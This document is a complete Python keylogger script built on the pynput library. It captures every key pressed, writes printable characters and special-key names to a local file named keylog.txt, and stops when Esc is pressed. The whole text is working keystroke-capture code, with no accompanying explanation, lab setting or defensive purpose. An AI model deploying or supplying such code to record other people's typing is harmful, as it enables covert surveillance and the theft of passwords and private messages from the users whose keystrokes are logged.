from pynput import keyboard

# File to store keystrokes
log_file = "keylog.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(str(key.char))  # Normal characters
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(" [" + str(key) + "] ")  # Special keys like Enter, Space

def on_release(key):
    # Stop keylogger when Esc is pressed
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False

print("Keylogger is running... (Press ESC to stop)")
# Start listening
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
